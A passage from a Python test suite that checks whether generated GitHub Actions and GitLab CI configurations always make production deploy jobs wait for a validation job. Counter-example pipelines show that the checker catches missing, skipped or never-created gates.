        raise _UnreadableGitlabRule(f"{label}: no `rules:` list to evaluate")
    for entry in rules:
        if _gl_rule_matches(entry, ctx, label):
            return entry.get("when") != "never"
    return False


def _gl_closure(name: str, jobs: dict, stages: list, created: set, label: str,
                stack: tuple = ()) -> set:
    assert name not in stack, f"{label}: `needs` cycle {stack + (name,)}"
    job = jobs[name]
    if "needs" in job:
        deps = []
        for need in job["needs"] or []:
            if isinstance(need, str):
                dep, optional = need, False
            elif isinstance(need, dict) and "job" in need:
                dep, optional = need["job"], bool(need.get("optional"))
            else:
                raise _UnreadableGitlabRule(f"{label}/{name}: `needs` entry {need!r}")
            if dep not in created:
                assert optional, (
                    f"{label}: {name!r} needs {dep!r}, which this pipeline does "
                    f"not create — GitLab refuses the whole pipeline.")
                continue
            deps.append(dep)
    else:
        mine = stages.index(job["stage"])
        deps = [j for j in created if stages.index(jobs[j]["stage"]) < mine]
    closure: set = set()
    for dep in deps:
        closure |= {dep} | _gl_closure(dep, jobs, stages, created, label, stack + (name,))
    return closure


def _gl_gate_contexts(pipeline: dict, label: str):
    jobs = _gitlab_jobs(pipeline)
    stages = list(pipeline["stages"])
    for ctx in _gl_contexts(jobs):
        created = {n for n, j in jobs.items() if _gl_created(j, ctx, f"{label}/{n}")}
        shape = f"{ctx['source']} pipeline, " + ", ".join(
            f"{k[0]}={'hit' if v else 'miss'}" for k, v in ctx.items() if k != "source")
        yield shape, created, (
            lambda n, created=created: _gl_closure(n, jobs, stages, created, label))


def _gh_gate_contexts(workflow: dict, label: str):
    jobs = workflow["jobs"]

    def closure(name, stack=()):
        assert name not in stack, f"{label}: `needs` cycle {stack + (name,)}"
        out: set = set()
        for dep in _needs_of(jobs[name]):
            out |= {dep} | closure(dep, stack + (name,))
        return out

    for event in _workflow_events(workflow, label):
        created = {n for n in jobs if _runs_under(n, event, jobs, label)}
        yield f"{event} run", created, closure


def _deploy_gate_violations(deploy_jobs: set, validator: str, contexts) -> list[str]:
    """The shared contract: both legs are graded by THIS function.

    A deploy job created in no context at all is reported too: otherwise a
    `when: never` (or an unreachable `if:`) would grade nothing and pass."""
    out = []
    seen: set = set()
    for shape, created, closure in contexts:
        seen |= deploy_jobs & created
        for job in sorted(deploy_jobs & created):
            if validator not in created:
                out.append(f"{shape}: {job!r} runs but {validator!r} is not created")
            elif validator not in closure(job):
                out.append(f"{shape}: {job!r} does not wait for {validator!r}")
    out.extend(f"{job!r} is created in no pipeline/run, so nothing graded it"
               for job in sorted(deploy_jobs - seen))
    return out


@pytest.mark.parametrize("ci,deploy", sorted(set(GH_COMBOS) | set(GL_COMBOS)))
def test_every_deploy_job_waits_for_validation_wherever_it_runs(
    generated, ci, deploy
) -> None:
    label = f"--ci {ci} --deploy {deploy}"
    legs = []
    if (ci, deploy) in GH_COMBOS:
        workflow = load_workflow(generated[(ci, deploy)] / _GH_WORKFLOW)
        deploy_jobs = {n for n, j in workflow["jobs"].items() if j.get("environment")}
        legs.append(("github", deploy_jobs, _gh_gate_contexts(workflow, label)))
    if (ci, deploy) in GL_COMBOS:
        pipeline = yaml.safe_load(
            (generated[(ci, deploy)] / _GL_PIPELINE).read_text(encoding="utf-8"))
        deploy_jobs = {n for n, j in _gitlab_jobs(pipeline).items() if j.get("environment")}
        legs.append(("gitlab", deploy_jobs, _gl_gate_contexts(pipeline, label)))
    assert legs
    for leg, deploy_jobs, contexts in legs:
        # Floor: with no deploy job found the loop grades nothing and passes.
        assert deploy_jobs, f"{label} ({leg}): no job declares `environment:`"
        violations = _deploy_gate_violations(deploy_jobs, _VALIDATION_JOB[leg], contexts)
        assert violations == [], (
            f"{label} ({leg}): a production deploy can run without validation "
            f"having run first in the same pipeline:\n  " + "\n  ".join(violations[:12]))


def test_the_deploy_gate_evaluator_can_say_no() -> None:
    """Counter-examples: the shape #4570 shipped, and a `needs:` that skips it."""
    def pipeline(validate_rules, check_needs=None):
        check = {"stage": "apply", "rules": [{"if": "$CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH"}]}
        if check_needs is not None:
            check["needs"] = check_needs
        return {
            "stages": ["validate", "apply"],
            "validate-config": {"stage": "validate", "rules": validate_rules},
            "check-chart": check,
            "apply": {"stage": "apply", "needs": ["check-chart"],
                      "environment": {"name": "production"},
                      "rules": [{"if": "$CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH"}]},
        }
    default = {"if": "$CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH"}
    changes = {"changes": ["conf.d/**/*"]}

    shipped = _deploy_gate_violations(
        {"apply"}, "validate-config", _gl_gate_contexts(pipeline([changes]), "x"))
    assert any("is not created" in v for v in shipped), shipped

    skipped = _deploy_gate_violations(
        {"apply"}, "validate-config",
        _gl_gate_contexts(pipeline([default, changes], check_needs=[]), "x"))
    assert any("does not wait" in v for v in skipped), skipped

    fixed = _deploy_gate_violations(
        {"apply"}, "validate-config", _gl_gate_contexts(pipeline([default, changes]), "x"))
    assert fixed == []

    with pytest.raises(_UnreadableGitlabRule):
        list(_gl_gate_contexts(pipeline([{"if": "$CI_COMMIT_TAG"}]), "x"))
    with pytest.raises(_UnreadableGitlabRule):
        list(_gl_gate_contexts(pipeline([default, {**changes, "when": "always"}]), "x"))

    never = pipeline([default, changes])
    never["apply"]["rules"] = [{"if": "$CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH",
                                "when": "never"}]
    vacuous = _deploy_gate_violations({"apply"}, "validate-config",
                                      _gl_gate_contexts(never, "x"))
    assert any("created in no pipeline" in v for v in vacuous), vacuous

    # GitHub leg: `apply` that does not need `validate`.
    workflow = {
        "on": {"pull_request": None, "workflow_dispatch": None},
        "jobs": {
            "validate": {"steps": []},
            "apply": {"if": "github.event_name == 'workflow_dispatch'",
                      "environment": "production", "steps": []},
        },
    }
    unneeded = _deploy_gate_violations(
        {"apply"}, "validate", _gh_gate_contexts(workflow, "x"))
    assert any("does not wait" in v for v in unneeded), unneeded
    workflow["jobs"]["apply"]["needs"] = ["validate"]
    assert _deploy_gate_violations(
        {"apply"}, "validate", _gh_gate_contexts(workflow, "x")) == []
